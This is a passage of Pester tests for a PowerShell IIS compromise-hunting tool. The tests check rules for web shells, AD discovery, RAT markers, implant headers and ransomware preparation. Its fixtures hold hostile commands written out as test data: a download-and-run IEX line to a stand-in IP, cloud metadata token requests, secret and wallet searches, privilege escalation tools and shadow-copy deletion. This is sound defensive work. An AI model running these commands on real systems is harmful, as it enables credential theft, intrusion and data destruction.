            TimestampUTC = ''; SourceFile = '+evil.log'; SourceLineNumber = '3'; SourceIP = '@1.2.3.4'; HttpMethod = '=1+1'; HttpStatus = '-1'
            MatchedIndicators = ''; CorrelationId = ''; RecommendedAction = 'r' }
        $csv = Get-ReportRows @($row) $true
        $csv.HttpMethod | Should -Be "'=1+1"
        $csv.SourceIP   | Should -Be "'@1.2.3.4"
        $csv.SourceFile | Should -Be "'+evil.log"
        $csv.HttpStatus | Should -Be "'-1"
        $csv.Check      | Should -Be 'x'
        (Get-ReportRows @($row) $false).HttpMethod | Should -Be '=1+1'
    }
    It 'counts <State> (optional source: <Optional>) as a gap: <Gap>' -ForEach @(
        @{ State = 'Access denied';          Optional = $false; Gap = $true }
        @{ State = 'Read failed';            Optional = $true;  Gap = $true }
        @{ State = 'Not configured';         Optional = $false; Gap = $true }
        @{ State = 'Not available';          Optional = $false; Gap = $true }
        @{ State = 'Not available';          Optional = $true;  Gap = $false }   # no Sysmon, or another antivirus: shown, but not exit code 3
        @{ State = 'Not configured';         Optional = $true;  Gap = $false }
        @{ State = 'No relevant events';     Optional = $false; Gap = $false }
        @{ State = 'Successfully inspected'; Optional = $false; Gap = $false }
    ) {
        Test-CoverageGap $State $Optional | Should -Be $Gap
    }
    It 'treats a network-path note as information, not as a failed read' {
        Test-LogNoteIsGap 'network/remote log path (reads may be slow; the share may change during analysis): \\srv\logs' | Should -BeFalse
        Test-LogNoteIsGap 'access denied: C:\logs\x'               | Should -BeTrue
        Test-LogNoteIsGap 'file cap (50000) reached under C:\logs' | Should -BeTrue
        Test-LogNoteIsGap 'log path not found: C:\nope'            | Should -BeTrue
    }
}


Describe 'Host checks (2.0.0 audit fixes)' {
    BeforeAll { $script:SelfSquashed = Get-SquashedText $Source }

    It 'recognises every rule test block as the tool''s own code' {
        foreach ($r in $NemRules) { Test-SelfScriptBlock ('{' + $r.Test.ToString() + '}') $SelfSquashed | Should -BeTrue }
    }
    It 'does not skip a foreign script that carries the old marker words' {
        Test-SelfScriptBlock 'IEX (irm http://198.51.100.7/a.ps1)  # NEMESIIS-HUNT-SELF Add-Finding' $SelfSquashed | Should -BeFalse
    }
    It 'does not treat a short fragment of the script as its own code' {
        Test-SelfScriptBlock 'whoami' $SelfSquashed | Should -BeFalse
    }
    It 'keeps indicator words out of the rule blocks, so their own 4104 log entries never match' {
        foreach ($r in $NemRules) { Test-CmdIoc $r.Test.ToString() | Should -BeFalse }
    }
    It 'does not flag the command that starts the tool, but still flags indicator text next to its name' {
        Test-CmdIoc '.\Valystrum-NemesIIS-Hunt.ps1 -ExitCode -Since 2026-12-01' | Should -BeFalse
        Test-CmdIoc '& C:\IR\Valystrum-NemesIIS-Hunt.ps1; cmd /c echo RCE:1'    | Should -BeTrue
    }
    It 'rates the w3wp child <Image> (<Cl>) as <Sev>' -ForEach @(
        @{ Image = 'C:\Windows\System32\cmd.exe';                             Cl = 'cmd /c dir';                   Sev = 'High' }
        @{ Image = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe'; Cl = 'csc.exe /noconfig @x.cmdline'; Sev = 'Info' }
        @{ Image = 'C:\inetpub\app\bin\roslyn\csc.exe';                       Cl = 'csc.exe /shared';              Sev = 'Info' }
        @{ Image = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe'; Cl = 'vbc.exe /noconfig';            Sev = 'Medium' }
        @{ Image = 'C:\Program Files\App\helper.exe';                         Cl = 'helper.exe';                   Sev = 'Medium' }
        @{ Image = 'C:\Windows\System32\notepad.exe';                         Cl = 'notepad.exe';                  Sev = 'High' }   # Sophos, ThreatDown
        @{ Image = 'C:\Program Files\Notepad++\notepad++.exe';                Cl = 'notepad++.exe x.txt';          Sev = 'Medium' }
        @{ Image = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe'; Cl = 'csc.exe zz_probe';             Sev = 'High' }
    ) {
        Get-WebChildSeverity $Image $Cl | Should -Be $Sev
    }
    It 'rates harvest category "<Cat>" (started by the web server: <Web>) as <Sev>' -ForEach @(
        @{ Cat = 'Archiving / staging';  Web = $false; Sev = 'Medium' }
        @{ Cat = 'Archiving / staging';  Web = $true;  Sev = 'High' }
        @{ Cat = 'Domain discovery';     Web = $false; Sev = 'Info' }
        @{ Cat = 'Domain discovery';     Web = $true;  Sev = 'High' }
        @{ Cat = 'ASP.NET machine keys'; Web = $false; Sev = 'High' }
        @{ Cat = 'Credential dumping';   Web = $false; Sev = 'High' }
    ) {
        Get-HarvestSeverity $Cat $Web | Should -Be $Sev
    }
    It 'keeps the always-High harvest categories in the pattern table' {
        $HarvestAlwaysHigh.Count | Should -BeGreaterThan 0
        foreach ($c in $HarvestAlwaysHigh) { $Harvest.Keys | Should -Contain $c }
    }
    It 'rates the IoC file name <Name> (new in the window: <Recent>, validly signed: <Signed>) as <Sev>' -ForEach @(
        @{ Name = 'install.ps1'; Recent = $true;  Signed = $false; Sev = 'High' }
        @{ Name = 'install.ps1'; Recent = $false; Signed = $false; Sev = 'Medium' }
        @{ Name = 'install.ps1'; Recent = $true;  Signed = $true;  Sev = 'Medium' }
        @{ Name = 'winsvc.exe';  Recent = $false; Signed = $false; Sev = 'High' }
        @{ Name = 'winsvc.exe';  Recent = $true;  Signed = $true;  Sev = 'High' }
    ) {
        Get-IocFileSeverity $Name $Recent $Signed | Should -Be $Sev
    }
    It 'finds no signer for an unsigned file or for a name that is not generic' -Skip:($env:OS -ne 'Windows_NT') {
        $unsigned = Join-Path $TestDrive 'install.ps1'; Set-Content -LiteralPath $unsigned -Value 'Write-Output 1'
        Get-GenericNameSigner (Get-Item -LiteralPath $unsigned) | Should -BeNullOrEmpty
        # A signed Windows binary under another name: the signature is not even looked at.
        Get-GenericNameSigner (Get-Item -LiteralPath (Join-Path $env:SystemRoot 'System32\cmd.exe')) | Should -BeNullOrEmpty
    }
    It 'reads each event log once' {
        ([regex]::Matches($Source, "Get-Evt -LogName 'Security' -Id 4688")).Count                               | Should -Be 1
        # one read of events 1, 3 and 22; image loads (7) are read apart, filtered to one DLL, so the read stays small
        ([regex]::Matches($Source, "Get-Evt -LogName 'Microsoft-Windows-Sysmon/Operational' -Id (?!7 )")).Count | Should -Be 1
        ([regex]::Matches($Source, "Get-Evt -LogName 'Microsoft-Windows-Sysmon/Operational' -Id 7 -Data @\{ ImageLoaded = ")).Count | Should -Be 1
        ([regex]::Matches($Source, "Get-Evt -LogName 'Microsoft-Windows-PowerShell/Operational' -Id 4104")).Count | Should -Be 1
    }
    It 'walks each web root once' {
        ([regex]::Matches($Source, 'Get-ChildItem -LiteralPath \$r -Recurse')).Count | Should -Be 1
    }
}


Describe 'Field Effect update 9: AD discovery markers (NEM-AD-001)' {
    BeforeAll {
        # Synthetic command built from Field Effect's description (the post gives the parts, not one literal string).
        $script:AdCmd = '"cmd" /c (del %TEMP%\o %TEMP%\e >nul 2>nul & echo ~~D~~ & hostname & echo ~~DNS~~ & echo %USERDOMAIN% %USERDNSDOMAIN% & echo ~~W~~ & whoami & echo ~~DA~~ & whoami /groups | findstr /i "Domain Admins" & echo ~~U~~ & net user /domain & echo ~~C~~ & net group "Domain Computers" /domain & echo ~~END~~) > %TEMP%\o 2> %TEMP%\e & echo NEMESIIS-END>>%TEMP%\o'
    }
    It 'finds the label <L>' -ForEach @(
        @{ L = 'D' }, @{ L = 'DNS' }, @{ L = 'W' }, @{ L = 'DA' }, @{ L = 'U' }, @{ L = 'C' }, @{ L = 'END' }
    ) {
        @(Get-AdMarkers "cmd /c echo ~~$L~~ & hostname") | Should -Be @($L)
    }
    It 'lists each label once, in order' {
        @(Get-AdMarkers 'echo ~~D~~ & hostname & echo ~~DA~~ & echo ~~D~~') | Should -Be @('D', 'DA')
    }
    It 'ignores other words between double tildes' {
        @(Get-AdMarkers 'echo ~~DAX~~ ~~X~~ ~D~ ~~ D ~~').Count | Should -Be 0
    }
    It 'rates the full discovery command from w3wp.exe as High with High confidence' {
        $m = Get-CommandRuleMatch $AdCmd $true
        $m.RuleId     | Should -Be 'NEM-AD-001'
        $m.Severity   | Should -Be 'High'
        $m.Confidence | Should -Be 'High'
        $m.EvidenceType | Should -Be 'PostExploitationActivity'
        @($m.MatchedIndicators).Count | Should -Be 7
    }
    It 'keeps it High but lowers the confidence without IIS ancestry' {
        $m = Get-CommandRuleMatch $AdCmd $false
        $m.Severity   | Should -Be 'High'
        $m.Confidence | Should -Be 'Moderate'
    }
    It 'rates one label next to a discovery command as Medium (<Web>)' -ForEach @(
        @{ Web = $true;  Conf = 'Moderate' }
        @{ Web = $false; Conf = 'Low' }
    ) {
        $m = Get-CommandRuleMatch 'cmd /c echo ~~U~~ & net user /domain' $Web
        $m.RuleId     | Should -Be 'NEM-AD-001'
        $m.Severity   | Should -Be 'Medium'
        $m.Confidence | Should -Be $Conf
    }
    It 'does not rate ordinary administration <Cmd> by itself' -ForEach @(
        @{ Cmd = 'net user /domain' }
        @{ Cmd = 'net group "Domain Computers" /domain' }
        @{ Cmd = 'whoami /groups | findstr /i "Domain Admins"' }
        @{ Cmd = 'cmd /c echo %USERDNSDOMAIN%' }
        @{ Cmd = 'notepad C:\docs\release-notes.md  # ~~C~~ was struck out' }
    ) {
        Get-CommandRuleMatch $Cmd $true | Should -BeNullOrEmpty
    }
    It 'reads the labels from an output file without returning its content' {
        $p = Join-Path $TestDrive 'o'
        Set-Content -LiteralPath $p -Value @('~~D~~', 'WEB01', '~~DA~~', 'CORP\svc_backup password=Winter2026!', '~~END~~', 'NEMESIIS-END')
        $l = @(Get-AdMarkersFromFile $p)
        $l | Should -Be @('D', 'DA', 'END')
        ($l -join ' ') | Should -Not -Match 'Winter2026|svc_backup|WEB01'
    }
    It 'reads only the start of a large output file' {
        $p = Join-Path $TestDrive 'e'
        Set-Content -LiteralPath $p -Value (('x' * 4096) + '~~DA~~')
        @(Get-AdMarkersFromFile $p 1024).Count | Should -Be 0
        @(Get-AdMarkersFromFile $p 8192)       | Should -Be @('DA')
    }
}

Describe 'Microsoft ARTEX and N-able command markers (NEM-ARTEX-001, NEM-RAT-001)' {
    # Services, scheduled tasks, Run values and running processes are matched with Test-CmdIoc / $CmdRegex only.
    It 'flags the marker in a service, task or Run value: <Text>' -ForEach @(
        @{ Text = 'C:\ProgramData\x.exe -m artex-7421' }
        @{ Text = 'C:\Users\Public\svhost.exe --owner 63ea7e71-dffd-4f44-9e4f-198188f7e4ff' }
        @{ Text = 'powershell -c "$h=@{''X-Bot-Secret''=''abc''}"' }
    ) {
        Test-CmdIoc $Text | Should -BeTrue
        $Text -match $CmdRegex | Should -BeTrue
    }
    It 'does not flag a word that only contains artex: <Text>' -ForEach @(
        @{ Text = 'C:\Program Files\Cartex-1234\app.exe' }
        @{ Text = 'C:\tools\artex-viewer.exe' }
    ) {
        Test-CmdIoc $Text | Should -BeFalse
    }
    It 'finds the ARTEX execution marker in <Cmd>' -ForEach @(
        @{ Cmd = 'cmd /c echo artex-7421' }
        @{ Cmd = 'C:\Windows\system32\cmd.exe /c "echo ARTEX-12 & whoami"' }
        @{ Cmd = 'powershell -c "Write-Output ARTEX-P5-OK"' }
    ) {
        $m = Get-CommandRuleMatch $Cmd $true
        $m.RuleId     | Should -Be 'NEM-ARTEX-001'
        $m.Severity   | Should -Be 'High'
        $m.Confidence | Should -Be 'High'
    }
    It 'lowers the confidence without IIS ancestry' {
        (Get-CommandRuleMatch 'cmd /c echo artex-7421' $false).Confidence | Should -Be 'Moderate'
    }
    It 'does not match the word ARTEX in <Cmd>' -ForEach @(
        @{ Cmd = 'notepad ARTEX.txt' }
        @{ Cmd = 'type "C:\docs\artex framework notes.md"' }
        @{ Cmd = 'echo cartex-12' }
        @{ Cmd = 'echo artex-' }
        @{ Cmd = 'echo artex-x1' }
        @{ Cmd = 'echo artex-1' }
    ) {
        Get-CommandRuleMatch $Cmd $true | Should -BeNullOrEmpty
    }
    It 'rates the N-able RAT owner GUID as High with High confidence' {
        $m = Get-CommandRuleMatch 'powershell -c "$o=''63ea7e71-dffd-4f44-9e4f-198188f7e4ff''"' $false
        $m.RuleId | Should -Be 'NEM-RAT-001'; $m.Severity | Should -Be 'High'; $m.Confidence | Should -Be 'High'
    }
    It 'rates the X-Bot-Secret header in a command as High with Moderate confidence' {
        $m = Get-CommandRuleMatch 'curl -H "X-Bot-Secret: abc" https://198.51.100.9/bots/poll' $false
        $m.RuleId | Should -Be 'NEM-RAT-001'; $m.Severity | Should -Be 'High'; $m.Confidence | Should -Be 'Moderate'
    }
    It 'does not rate a bots/register path on its own' {
        Get-CommandRuleMatch 'curl https://chat.example.org/bots/register' $true | Should -BeNullOrEmpty
    }
    It 'keeps the new marker words out of its own function bodies' {
        foreach ($fn in 'Get-CommandRuleMatch', 'Get-AdMarkers', 'Get-AdMarkersFromFile', 'Get-CompileExecChains') {
            $body = (Get-Command $fn).Definition
            Get-CommandRuleMatch $body $true | Should -BeNullOrEmpty -Because $fn
            Test-CmdIoc $body | Should -BeFalse -Because $fn
        }
    }
}

Describe 'Post-exploitation harvest categories (NEM-ARTEX-004)' {
    It 'matches <Cmd> as <Cat>' -ForEach @(
        @{ Cat = 'Domain discovery';             Cmd = 'whoami /groups | findstr /i "Domain Admins"' }
        @{ Cat = 'Domain discovery';             Cmd = 'net group "Domain Computers" /domain' }
        @{ Cat = 'Secret store search (Vault)';  Cmd = 'findstr /si "VAULT_TOKEN" C:\inetpub\*.config' }
        @{ Cat = 'Secret store search (Vault)';  Cmd = 'Get-ChildItem -Recurse C:\apps | Select-String -Pattern hashicorp' }
        @{ Cat = 'Domain share access';          Cmd = 'net use \\dc01\IPC$ /user:corp\svc x' }
        @{ Cat = 'Domain share access';          Cmd = 'dir \\corp.local\SYSVOL' }
        @{ Cat = 'Domain share access';          Cmd = 'dir \\dc01\NETLOGON\scripts' }
        @{ Cat = 'Azure Arc identity endpoint';  Cmd = 'curl -H Metadata:true "http://localhost:40342/metadata/identity/oauth2/token?resource=https://management.azure.com"' }
        @{ Cat = 'Privilege escalation tools';   Cmd = 'C:\Windows\Temp\GodPotato-NET4.exe -cmd "cmd /c whoami"' }
        @{ Cat = 'Privilege escalation tools';   Cmd = 'PrintSpoofer64.exe -i -c cmd' }
        @{ Cat = 'Cloud instance credentials';   Cmd = 'curl http://169.254.169.254/metadata/identity/oauth2/token' }
    ) {
        $Cmd | Should -Match $Harvest[$Cat]
    }
    # ReliaQuest: the environment printed with set and filtered for cloud and AI keys; the web root and user profiles
    # searched for wallet terms.
    It 'matches the secret search <Cmd> as <Cat>' -ForEach @(
        @{ Cat = 'Winlogon / env secrets'; Cmd = 'cmd.exe /c set | findstr /i "AWS_"' }
        @{ Cat = 'Winlogon / env secrets'; Cmd = 'cmd /c set|findstr /i "API_KEY TOKEN"' }
        @{ Cat = 'Wallet search';          Cmd = 'findstr /s /i /m "bitcoin ethereum metamask" C:\inetpub\wwwroot\*.*' }
        @{ Cat = 'Wallet search';          Cmd = "Get-ChildItem C:\Users -Recurse | Select-String -Pattern 'mnemonic','seed phrase'" }
    ) {
        $Harvest[$Cat] | Should -Not -BeNullOrEmpty
        $Cmd | Should -Match $Harvest[$Cat]
    }
    It 'does not take <Cmd> for a secret search' -ForEach @(
        @{ Cat = 'Winlogon / env secrets'; Cmd = 'cmd /c set | findstr /i PATH' }
        @{ Cat = 'Winlogon / env secrets'; Cmd = 'cmd /c set | findstr /i JAVA_HOME & echo token' }
        @{ Cat = 'Wallet search';          Cmd = 'findstr /i bitcoin C:\data\prices.txt' }
        @{ Cat = 'Wallet search';          Cmd = 'echo metamask mnemonic' }
        @{ Cat = 'Wallet search';          Cmd = "Select-String -Path C:\certs\*.txt -Pattern 'wallet','private key'" }
    ) {
        $Harvest[$Cat] | Should -Not -BeNullOrEmpty
        $Cmd | Should -Not -Match $Harvest[$Cat]
    }
    It 'rates a wallet search High from the web server and Medium otherwise' {
        Get-HarvestSeverity 'Wallet search' $true | Should -Be 'High'
        Get-HarvestSeverity 'Wallet search' $false | Should -Be 'Medium'
    }
    It 'does not count the Azure Arc endpoint twice' {
        'curl http://localhost:40342/metadata/identity/oauth2/token' | Should -Not -Match $Harvest['Cloud instance credentials']
    }
    It 'leaves ordinary commands alone' {
        foreach ($cmd in 'dir C:\inetpub\wwwroot', 'net use Z: \\fileserver\projects', 'ipconfig /all', 'whoami') {
            foreach ($cat in 'Secret store search (Vault)', 'Domain share access', 'Azure Arc identity endpoint', 'Privilege escalation tools') {
                $cmd | Should -Not -Match $Harvest[$cat] -Because "$cat / $cmd"
            }
        }
    }
    It 'rates <Cat> (started by the web server: <Web>) as <Sev>' -ForEach @(
        @{ Cat = 'Secret store search (Vault)'; Web = $false; Sev = 'Info' }
        @{ Cat = 'Secret store search (Vault)'; Web = $true;  Sev = 'High' }
        @{ Cat = 'Domain share access';         Web = $false; Sev = 'Info' }
        @{ Cat = 'Domain share access';         Web = $true;  Sev = 'High' }
        @{ Cat = 'Azure Arc identity endpoint'; Web = $false; Sev = 'Info' }
        @{ Cat = 'Privilege escalation tools';  Web = $false; Sev = 'High' }
    ) {
        Get-HarvestSeverity $Cat $Web | Should -Be $Sev
    }
    It 'tags only the new categories with NEM-ARTEX-004' {
        foreach ($c in 'Secret store search (Vault)', 'Domain share access', 'Azure Arc identity endpoint', 'Privilege escalation tools') { $HarvestRuleIds[$c] | Should -Be 'NEM-ARTEX-004' }
        $HarvestRuleIds['Archiving / staging'] | Should -BeNullOrEmpty
    }
}

Describe 'Compile-and-execute chain (NEM-ARTEX-002)' {
    BeforeAll {
        $script:T0 = [datetime]'2026-12-11 10:00:00'
        function New-ProcEvent([double]$Sec, [string]$Image, [string]$ParentImage, $ParentPid, [string]$Cl) {
            [pscustomobject]@{ Time = $T0.AddSeconds($Sec); Image = $Image; ParentImage = $ParentImage; ParentPid = $ParentPid; CommandLine = $Cl; Source = '4688' }
        }
        $script:W3 = 'C:\Windows\System32\inetsrv\w3wp.exe'
        $script:Vbc = New-ProcEvent 0 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe' $W3 4242 'vbc.exe /noconfig @x.cmdline'
        $script:Cmd = New-ProcEvent 1 'C:\Windows\System32\cmd.exe' $W3 4242 'cmd /c echo artex-7421'
        $script:Dll = [pscustomobject]@{ FullName = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1\2\App_Web_default.aspx.cdcab7d2.x1.dll'; LastWriteTime = $T0.AddSeconds(0.5) }
    }
    It 'links compiler, App_Web assembly and command from the same w3wp.exe' {
        $c = @(Get-CompileExecChains @($Vbc, $Cmd) @($Dll) 120 $true)
        $c.Count | Should -Be 1
        $c[0].DllState | Should -Be 'observed'
        $c[0].Command.CommandLine | Should -Be 'cmd /c echo artex-7421'
        $c[0].W3wpPid | Should -Be 4242
    }
    It 'reports the missing assembly stage instead of requiring it (<State>)' -ForEach @(
        @{ Observable = $true;  State = 'not observed' }
        @{ Observable = $false; State = 'not observable' }
    ) {
        $c = @(Get-CompileExecChains @($Vbc, $Cmd) @() 120 $Observable)
        $c.Count | Should -Be 1
        $c[0].DllState | Should -Be $State
    }
    It 'does not link <Why>' -ForEach @(
        @{ Why = 'a command from another w3wp.exe';   Owner = 9999; Sec = 1 }
        @{ Why = 'a command outside the time window';  Owner = 4242; Sec = 600 }
        @{ Why = 'a command before the compiler ran'; Owner = 4242; Sec = -5 }
    ) {
        $other = New-ProcEvent $Sec 'C:\Windows\System32\cmd.exe' $W3 $Owner 'cmd /c whoami'
        @(Get-CompileExecChains @($Vbc, $other) @($Dll) 120 $true).Count | Should -Be 0
    }
    It 'needs a command: a compile on its own is normal page compilation' {
        @(Get-CompileExecChains @($Vbc) @($Dll) 120 $true).Count | Should -Be 0
    }
    It 'accepts a shell started by the compiler itself' {
        $child = New-ProcEvent 2 'C:\Windows\System32\cmd.exe' 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe' 777 'cmd /c whoami'
        @(Get-CompileExecChains @($Vbc, $child) @() 120 $true).Count | Should -Be 1
    }
    It 'reads a process id given as <In>' -ForEach @(
        @{ In = '0x1a2c'; Out = 6700 }, @{ In = '6700'; Out = 6700 }, @{ In = ''; Out = $null }, @{ In = 'n/a'; Out = $null }
    ) {
        ConvertTo-ProcessId $In | Should -Be $Out
    }
}

Describe 'Web-shell placement (NEM-ARTEX-003)' {
    It 'counts a command as naming sh.aspx only for the file itself: <Cmd>' -ForEach @(
        @{ Cmd = 'curl http://localhost/owa/sh.aspx'; Hit = $true }
        @{ Cmd = 'copy x.txt C:\inetpub\wwwroot\sh.aspx'; Hit = $true }
        @{ Cmd = 'srv.exe "sh.aspx"'; Hit = $true }
        @{ Cmd = 'curl http://localhost/publish.aspx'; Hit = $false }
        @{ Cmd = 'curl http://localhost/refresh.aspx'; Hit = $false }
        @{ Cmd = 'type C:\site\my-sh.aspx'; Hit = $false }
    ) {
        $Cmd -match $ShAspxRefRx | Should -Be $Hit
    }
    It 'rates sh.aspx (new: <Recent>, Office Web Apps root: <Owa>, srv.exe seen: <Srv>) as <Sev>/<Conf>' -ForEach @(
        @{ Recent = $false; Owa = $false; Srv = $false; Sev = 'Medium'; Conf = 'Low' }
        @{ Recent = $true;  Owa = $false; Srv = $false; Sev = 'Medium'; Conf = 'Moderate' }
        @{ Recent = $false; Owa = $false; Srv = $true;  Sev = 'Medium'; Conf = 'Moderate' }
        @{ Recent = $true;  Owa = $true;  Srv = $false; Sev = 'High';   Conf = 'Moderate' }
        @{ Recent = $true;  Owa = $false; Srv = $true;  Sev = 'High';   Conf = 'Moderate' }
        @{ Recent = $true;  Owa = $true;  Srv = $true;  Sev = 'High';   Conf = 'High' }
    ) {
        $r = Get-ShAspxRating $Recent $Owa $Srv
        $r.Severity | Should -Be $Sev
        $r.Confidence | Should -Be $Conf
    }
    It 'recognises an Office Web Apps path' {
        Test-OfficeWebAppsPath 'C:\Program Files\Microsoft Office Web Apps\Web\sh.aspx' | Should -BeTrue
        Test-OfficeWebAppsPath 'C:\inetpub\wwwroot\sh.aspx' | Should -BeFalse
    }
}

Describe 'Implant control header in IIS logs (NEM-HTTP-008)' {
    BeforeAll {
        function New-HdrLog([string]$Field, [string]$Value) {
            $p = Join-Path $TestDrive ([guid]::NewGuid().ToString('N') + '.log')
            [IO.File]::WriteAllLines($p, [string[]]@("#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status $Field", "2026-12-10 09:00:00 198.51.100.9 GET /index.html - 200 $Value"))
            Get-Item -LiteralPath $p
        }
    }
    BeforeEach { $script:Captured.Clear() }
    It 'reports a header the client sent, or one logged without its side (<Field>), as Medium NEM-HTTP-011' -ForEach @(
        @{ Field = 'X-Cmd' }, @{ Field = 'cs(X-Cmd)' }, @{ Field = 'X-P' }, @{ Field = 'cs(X-P)' }, @{ Field = 'X-Marker' }
        @{ Field = 'cs(X-Marker)' }, @{ Field = 'X-NT' }, @{ Field = 'cs(X-NT)' }
    ) {
        [void](Invoke-IisLogScan -Files @(New-HdrLog $Field 'whoami') -Since ([datetime]'2026-12-01') -Staged @())
        @($Captured | Where-Object RuleId -eq 'NEM-HTTP-008').Count | Should -Be 0
        $hit = @($Captured | Where-Object RuleId -eq 'NEM-HTTP-011')
        $hit.Count | Should -Be 1
        $hit[0].Severity | Should -Be 'Medium'
        $hit[0].EvidenceType | Should -Be 'ExploitationAttempt'
    }
    It 'reports a header the server sent (<Field>) as High NEM-HTTP-008' -ForEach @(@{ Field = 'sc(X-Marker)' }, @{ Field = 'sc(X-NT)' }) {
        [void](Invoke-IisLogScan -Files @(New-HdrLog $Field 'whoami') -Since ([datetime]'2026-12-01') -Staged @())
        $hit = @($Captured | Where-Object RuleId -eq 'NEM-HTTP-008')
        $hit.Count | Should -Be 1
        $hit[0].Severity | Should -Be 'High'
        $hit[0].Confidence | Should -Be 'Moderate'
        $hit[0].EvidenceType | Should -Be 'PostExploitationActivity'
    }
    It 'takes the side of a field IIS logs under its own name from applicationHost.config' {
        # IIS 8.5+ logs a custom field under the name the admin chose, without cs() or sc(); only the configuration
        # says whether it is a request or a response header.
        $xml = [xml]'<configuration><system.applicationHost><sites><siteDefaults><logFile><customFields>
            <add logFieldName="X-Marker" sourceName="X-Marker" sourceType="ResponseHeader" />
            <add logFieldName="cmd" sourceName="X-Cmd" sourceType="RequestHeader" />
            <add logFieldName="X-Test" sourceName="X-Test" sourceType="ResponseHeader" />
            </customFields></logFile></siteDefaults></sites></system.applicationHost></configuration>'
        $saved = $script:ConfigLogFields
        try {
            $script:ConfigLogFields = Get-CustomLogFields $xml
            Get-ImplantFieldSide 'X-Marker' | Should -Be 'Response'
            Get-ImplantFieldSide 'cmd' | Should -Be 'Request'
            Get-ImplantFieldSide 'X-Test' | Should -BeNullOrEmpty
            [void](Invoke-IisLogScan -Files @(New-HdrLog 'X-Marker' 'ok') -Since ([datetime]'2026-12-01') -Staged @())
            @($Captured | Where-Object { $_.RuleId -eq 'NEM-HTTP-008' -and $_.Severity -eq 'High' }).Count | Should -Be 1
            $Captured.Clear()
            [void](Invoke-IisLogScan -Files @(New-HdrLog 'cmd' 'whoami') -Since ([datetime]'2026-12-01') -Staged @())
            @($Captured | Where-Object { $_.RuleId -eq 'NEM-HTTP-011' }).Count | Should -Be 1
        } finally { $script:ConfigLogFields = $saved }
    }
    It 'stays quiet when the header column is empty' {
        [void](Invoke-IisLogScan -Files @(New-HdrLog 'X-Cmd' '-') -Since ([datetime]'2026-12-01') -Staged @())
        @($Captured | Where-Object { $_.RuleId -in 'NEM-HTTP-008', 'NEM-HTTP-011' }).Count | Should -Be 0
    }
    It 'records whether the header was logged at all, so absence is not read as clean' {
        $script:LogFieldsSeen.Clear()
        [void](Invoke-IisLogScan -Files @(New-HdrLog 'cs(User-Agent)' 'curl') -Since ([datetime]'2026-12-01') -Staged @())
        Get-ImplantHeaderCoverage $true | Should -Be 'Not configured'
        [void](Invoke-IisLogScan -Files @(New-HdrLog 'cs(X-Cmd)' '-') -Since ([datetime]'2026-12-01') -Staged @())
        Get-ImplantHeaderCoverage $true | Should -Be 'Successfully inspected'
        $script:LogFieldsSeen.Clear()
        [void](Invoke-IisLogScan -Files @(New-HdrLog 'cs(X-P)' '-') -Since ([datetime]'2026-12-01') -Staged @())
        Get-ImplantHeaderCoverage $true | Should -Be 'Successfully inspected'
    }
}

Describe '360 report: Weaxor and Sorry ransomware cases' {
    It 'carries the IPs 360 reported' {
        foreach ($ip in '103.96.1.40', '103.96.1.50', '157.254.222.237', '111.55.75.72', '47.94.191.186', '47.76.167.113', '95.137.214.89') { $IocIPs | Should -Contain $ip }
    }
    It 'rates a scanner IP on shared or dynamic infrastructure as Medium / Low when it is the only match: <Text>' -ForEach @(
        @{ Text = 'w3wp.exe -> 47.94.191.186:80'; Sev = 'Medium'; Conf = 'Low' }
        @{ Text = 'dns 111.55.75.72'; Sev = 'Medium'; Conf = 'Low' }
        @{ Text = 'w3wp.exe -> 103.96.1.40:443'; Sev = 'High'; Conf = 'Moderate' }
        @{ Text = '47.76.167.113 and 103.96.1.50'; Sev = 'High'; Conf = 'Moderate' }
    ) {
        $r = Get-NetIocRating $Text
        $r.Severity | Should -Be $Sev
        $r.Confidence | Should -Be $Conf
    }
    It 'keeps the shared-infrastructure list equal to the Low-confidence IPs in the catalogue, each with an expiry date' {
        $cat = @((ConvertFrom-Json ([IO.File]::ReadAllText((Join-Path (Split-Path $PSScriptRoot -Parent) 'data\indicators.json')))) | ForEach-Object { $_ })
        $low = @($cat | Where-Object { $_.type -eq 'ipv4' -and $_.confidence -eq 'Low' -and $_.review_status -ne 'Retired' })
        @($low.value | Sort-Object) | Should -Be @($SharedInfraIPs | Sort-Object)
        foreach ($r in $low) { $r.PSObject.Properties.Name | Should -Contain 'expires' -Because $r.id }
    }
    It 'names the probe leftover <Name> as a suspicious temp file: <Hit>' -ForEach @(
        @{ Name = 'nf54ee217e38e.txt'; Hit = $true }
        @{ Name = 'n9d5927284cf2.txt'; Hit = $true }
        @{ Name = 'notes.txt'; Hit = $false }
        @{ Name = 'n1234.txt'; Hit = $false }
        @{ Name = 'nf54ee217e38e1.txt'; Hit = $false }
    ) {
        $TempNameRegex | Should -Not -BeNullOrEmpty
        $Name -match $TempNameRegex | Should -Be $Hit
    }
    It 'recognises a fake svchost name in System32: <Name> is <Hit>' -ForEach @(
        @{ Name = 'svchost.Wbrqd.exe'; Hit = $true }
        @{ Name = 'svchost.exe'; Hit = $false }
        @{ Name = 'svchost.exe.mui'; Hit = $false }
    ) {
        $FakeSvchostRx | Should -Not -BeNullOrEmpty
        $Name -match $FakeSvchostRx | Should -Be $Hit
    }
    It 'recognises a Weaxor-encrypted file name: <Name> is <Hit>' -ForEach @(
        @{ Name = 'orders.mdf.wxx'; Hit = $true }
        @{ Name = 'index.aspx.WXX'; Hit = $true }
        @{ Name = 'archive.wxxx'; Hit = $false }
    ) {
        $RansomExtRx | Should -Not -BeNullOrEmpty
        $Name -match $RansomExtRx | Should -Be $Hit
    }
    It 'matches ransomware preparation: <Cmd>' -ForEach @(
        @{ Cat = 'Shadow copy / backup deletion'; Cmd = 'vssadmin.exe delete shadows /all /quiet' }
        @{ Cat = 'Shadow copy / backup deletion'; Cmd = 'wmic shadowcopy delete' }
        @{ Cat = 'Shadow copy / backup deletion'; Cmd = 'powershell -c "Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }"' }
        @{ Cat = 'Shadow copy / backup deletion'; Cmd = 'wbadmin delete catalog -quiet' }
        @{ Cat = 'Shadow copy / backup deletion'; Cmd = 'bcdedit /set {default} recoveryenabled No' }
        @{ Cat = 'Shadow copy / backup deletion'; Cmd = 'cipher /w:C:\' }
